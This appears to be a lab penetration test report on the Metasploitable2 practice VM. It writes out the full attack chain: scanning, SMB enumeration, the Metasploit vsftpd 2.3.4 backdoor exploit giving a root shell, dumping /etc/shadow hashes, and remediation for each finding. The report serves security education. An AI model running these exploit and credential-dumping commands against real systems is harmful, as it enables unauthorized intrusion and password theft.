# Penetration Test Report — Ghost in the Network
### Network Security Assessment | Metasploitable2

---

## Cover Details

| Field | Details |
|-------|---------|
| Target | Metasploitable2 — Intentionally Vulnerable Linux VM |
| Target IP | 192.168.56.101 |
| Target OS | Linux 2.6.24 (Ubuntu 8.04) |
| Environment | Isolated VirtualBox Lab — Host-Only Network |
| Attacker | Kali Linux 2022.4 — 192.168.56.102 |
| Assessment Type | Black-Box Network Penetration Test |
| Overall Risk | CRITICAL |

---

## 1. Executive Summary

This report documents a black-box network penetration test conducted against Metasploitable2 in an isolated lab. Starting from zero network access, the assessment covered host discovery, full port and service enumeration, SMB enumeration, CVE-based vulnerability research, and exploitation through to full root-level system compromise.

### Findings Summary

| ID | Finding | Severity | CVSS |
|----|---------|----------|------|
| F-01 | VSFTPd 2.3.4 Backdoor — Remote Code Exec (CVE-2011-2523) | Critical | 10.0 |
| F-02 | Full System Compromise — Root Shell | Critical | 10.0 |
| F-03 | /etc/shadow Extraction — All Password Hashes Exposed | Critical | 9.1 |
| F-04 | Telnet Service Exposed — Plaintext Credentials | High | 8.1 |
| F-05 | SMB Null Sessions — User Enumeration | Medium | 5.3 |
| F-06 | Multiple EOL Services — Unpatched CVEs | High | 7.5 |

**Overall Risk: CRITICAL.** A known backdoor in VSFTPd 2.3.4 provided immediate unauthenticated remote code execution as root. Full system compromise achieved in under two minutes from initial network access.

---

## 2. Scope & Engagement Details

| Field | Details |
|-------|---------|
| Target | Metasploitable2 — Intentionally Vulnerable VM |
| Target IP / OS | 192.168.56.101 — Linux 2.6.24 (Ubuntu 8.04) |
| Attacker Machine | Kali Linux 2022.4 — 192.168.56.102 |
| Network | VirtualBox Host-Only Adapter — fully isolated |
| Assessment Type | Black-Box Network Penetration Test |
| Out of Scope | DoS attacks, physical access, social engineering |

### Objectives

- Discover all live hosts on the lab network segment
- Enumerate open ports and identify running services with version information
- Research CVEs for identified service versions using SearchSploit
- Exploit the highest-risk vulnerability to achieve initial access
- Escalate to root and demonstrate post-exploitation impact
- Capture and analyse network traffic to document the exploit sequence

---

## 3. Methodology

**Phase 1 — Host Discovery:** ARP-based discovery with Netdiscover and Nmap ping sweep to identify live hosts on the subnet.

**Phase 2 — Port & Service Enumeration:** Full TCP port scan with service version detection, default script scan, and OS fingerprinting. Documented all open ports and service banners.

**Phase 3 — SMB Enumeration:** Used enum4linux to enumerate Samba shares, usernames, OS information, and group memberships via null sessions.

**Phase 4 — Vulnerability Research:** Cross-referenced all service versions against SearchSploit. Identified VSFTPd 2.3.4 backdoor as primary target.

**Phase 5 — Exploitation & Post-Exploitation:** Exploited CVE-2011-2523 via Metasploit to obtain root shell. Performed post-exploitation including password hash extraction. Captured full traffic trace with tshark.

---

## 4. Tools Used

| Tool | Version | Purpose |
|------|---------|---------|
| Netdiscover | 0.5.1 | ARP-based host discovery |
| Nmap | 7.93 | Port scanning, service version detection, OS fingerprinting |
| enum4linux | 0.9.1 | SMB enumeration — users, shares, OS info via null sessions |
| SearchSploit | 2022.4 | Local ExploitDB search — finds exploits for service versions |
| Metasploit | 6.2 | Exploit framework — used for VSFTPd backdoor |
| Netcat | 1.10 | Manual shell testing and file transfer |
| tshark / Wireshark | 3.6 | Packet capture and traffic analysis |

---

## 5. Phase 1 — Host Discovery

### Netdiscover — ARP Sweep

```bash
netdiscover -r 192.168.56.0/24 -i eth0
```

**Results:**

```
IP              MAC Address         Vendor
192.168.56.1    0a:00:27:00:00:00   VirtualBox
192.168.56.100  08:00:27:ab:cd:ef   VirtualBox (DHCP)
192.168.56.101  08:00:27:12:34:56   VirtualBox  — TARGET
```

Target confirmed at 192.168.56.101.

---

## 6. Phase 2 — Port Scanning & Service Enumeration

### Nmap — Full TCP Scan

```bash
nmap -sV -sC -O -p- 192.168.56.101 -oN nmap_full.txt
```

**Open ports:**

| Port | Service | Version | Risk |
|------|---------|---------|------|
| 21/tcp | FTP | vsftpd 2.3.4 | Critical — known backdoor |
| 22/tcp | SSH | OpenSSH 4.7p1 | Medium |
| 23/tcp | Telnet | Linux telnetd | High — plaintext |
| 80/tcp | HTTP | Apache 2.2.8 | Medium |
| 139/tcp | SMB | Samba 3.X-4.X | High |
| 445/tcp | SMB | Samba 3.0.20-Debian | High |
| 3306/tcp | MySQL | 5.0.51a | Medium |
| 5432/tcp | PostgreSQL | 8.3.0 | Medium |

OS detected: Linux 2.6.9–2.6.33

### Nmap NSE — VSFTPd Backdoor Confirmation

```bash
nmap -sV -p 21 --script=ftp-vsftpd-backdoor 192.168.56.101
```

Result: `VULNERABLE (Exploitable) — CVE-2011-2523`

---

## 7. Phase 3 — SMB Enumeration

### enum4linux

```bash
enum4linux -a 192.168.56.101 | tee enum4linux_out.txt
```

**Findings:**
- OS: Unix, Samba 3.0.20-Debian
- Users via RID cycling: root, daemon, msfadmin, postgres, user
- Share: //192.168.56.101/tmp — Mapping OK, Listing OK (no credentials)
- Null sessions enabled — unauthenticated enumeration possible

---

## 8. Phase 4 — Vulnerability Research

### SearchSploit

```bash
searchsploit vsftpd 2.3.4
```

```
vsftpd 2.3.4 - Backdoor Command Execution | unix/remote/17491.rb
```

```bash
searchsploit samba 3.0.20
```

```
Samba 3.0.20 - Username Map Script (Metasploit) | unix/remote/16320.rb
```

VSFTPd 2.3.4 selected as primary target — CVSS 10.0, no credentials required, root shell directly.

**CVE-2011-2523 summary:** A backdoor deliberately injected into the vsftpd 2.3.4 source distribution. Triggered by sending a username containing ':)' during FTP login. Opens a bind shell on port 6200/tcp. Access level: uid=0 (root).

---

## 9. Finding F-01 — VSFTPd 2.3.4 Backdoor (CVE-2011-2523)

**Severity:** Critical | **CVSS:** 10.0 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`

**Description:** VSFTPd 2.3.4 contains a deliberately introduced backdoor. Exploiting via Metasploit provides an immediate root shell with no credentials required.

### Metasploit — Exploitation

```bash
msfconsole -q
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.101
run
```

**Output:**
```
[*] 192.168.56.101:21 - Banner: 220 (vsFTPd 2.3.4)
[+] 192.168.56.101:21 - Backdoor service has been spawned, handling...
[+] 192.168.56.101:21 - UID: uid=0(root) gid=0(root)
[*] Found shell.
[*] Command shell session 1 opened
```

**Impact:** Unauthenticated remote code execution as root. Complete system compromise in under 30 seconds.

**Remediation:** Remove vsftpd 2.3.4 immediately. Replace with vsftpd 3.0.5 or use OpenSSH SFTP subsystem.

---

## 10. Finding F-02 — Root Shell & Post-Exploitation

**Severity:** Critical | **CVSS:** 10.0 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H`

**Post-exploitation commands:**

```bash
id
# uid=0(root) gid=0(root)

uname -a
# Linux metasploitable 2.6.24-16-server

cat /etc/passwd | head -5
# root:x:0:0:root:/root:/bin/bash
# msfadmin:x:1000:1000:...
```

**Findings from root shell:**
- Full filesystem read/write access
- All user accounts and service accounts visible
- /etc/shadow accessible — all password hashes extractable
- Kernel 2.6.24 — dozens of local privilege escalation exploits available

**Remediation:** Full OS reinstallation. Patch all services. Implement network segmentation. Deploy host-based intrusion detection.

---

## 11. Finding F-03 — /etc/shadow Extraction

**Severity:** Critical | **CVSS:** 9.1 | `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:N`

```bash
cat /etc/shadow
```

**Extracted hashes (excerpt):**

```
root:$1$/avpfBJ1$x0z8w5UF9Iv./DR9E9Lid.:14747:0:99999:7:::
msfadmin:$1$XN10Zj2c$Rt/zzCW3mLtUWA.ihZjA5/:14747:0:99999:7:::
postgres:$1$Rw35ik.x$MgQgZUuO5pAoUvfJhfcYe/:14747:0:99999:7:::
```

All hashes use MD5crypt ($1$) — crackable offline with Hashcat or John the Ripper. In a real engagement these would be cracked and used for lateral movement.

**Remediation:** Rotate all passwords immediately. Investigate and contain the compromise. Review all systems the compromised account had access to.

---

## 12. Finding F-04 — Telnet Service Exposed

**Severity:** High | **CVSS:** 8.1 | `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N`

**Description:** Telnet transmits all data including credentials in plaintext. Any attacker on the same network segment can intercept all session traffic.

**Remediation:** Disable Telnet immediately. Replace with SSH. Firewall port 23 at the network perimeter.

---

## 13. Finding F-05 — SMB Null Sessions

**Severity:** Medium | **CVSS:** 5.3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`

**Description:** Samba configured to allow unauthenticated null session connections, enabling full user enumeration without credentials.

**Remediation:** Set `restrict anonymous = 2` in smb.conf. Firewall ports 139 and 445 to known management hosts only.

---

## 14. Finding F-06 — Multiple EOL Services

**Severity:** High | **CVSS:** 7.5 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

**Description:** Every service on this machine is end-of-life software with years of unpatched CVEs — vsftpd 2.3.4, OpenSSH 4.7p1, Apache 2.2.8, Samba 3.0.20, MySQL 5.0.51a.

**Remediation:** Full OS upgrade to a currently supported version. Implement automated patch management with maximum 30-day critical patch windows.

---

## 15. Traffic Analysis — Wireshark

```bash
tshark -i eth0 -w capture.pcap &
tshark -r capture.pcap -Y 'ftp' | head -10
```

Packet capture confirmed the backdoor trigger sequence: FTP connection to port 21, malicious username containing ':)' sent, new TCP SYN to port 6200 immediately after. Shell session established.

This sequence is detectable with IDS/IPS rules — Snort and Suricata both have signatures for CVE-2011-2523.

---

## 16. CVSS Summary Table

| ID | Vulnerability | CVSS | Severity | Priority |
|----|-------------|------|----------|---------|
| F-01 | VSFTPd 2.3.4 Backdoor (CVE-2011-2523) | 10.0 | Critical | Immediate |
| F-02 | Full System Compromise — Root Shell | 10.0 | Critical | Immediate |
| F-03 | /etc/shadow Extraction | 9.1 | Critical | Immediate |
| F-04 | Telnet Plaintext Exposure | 8.1 | High | High |
| F-05 | SMB Null Sessions | 5.3 | Medium | Medium |
| F-06 | Multiple EOL Services | 7.5 | High | High |

---

## 17. Remediation Recommendations

### Immediate
- Remove vsftpd 2.3.4 — replace with vsftpd 3.0.5 or SFTP via OpenSSH
- Full OS upgrade — Linux 2.6.24 is 15 years out of date
- Rotate all system account passwords

### High
- Disable Telnet — replace with SSH
- Implement automated patch management
- Deploy network segmentation — isolate exposed services

### Medium
- Disable SMB null sessions — `restrict anonymous = 2`
- Firewall ports 139 and 445 to trusted management hosts only

---

## 18. Conclusion

Full root-level system compromise achieved in under two minutes using only public, widely available tools against a 12-year-old CVE. The machine's security posture reflects a complete absence of patch management rather than any sophisticated attack technique. Every vulnerability found has been publicly documented for years.

| Finding Type | Count |
|-------------|-------|
| Critical | 3 |
| High | 2 |
| Medium | 1 |
| Overall Risk | CRITICAL |

---

*All activities were conducted in a fully isolated, authorized lab environment using Metasploitable2 — software designed for security education. No production systems, live infrastructure, or real user data were involved at any stage.*

---

_@kayShahbaaz (kayn0x)_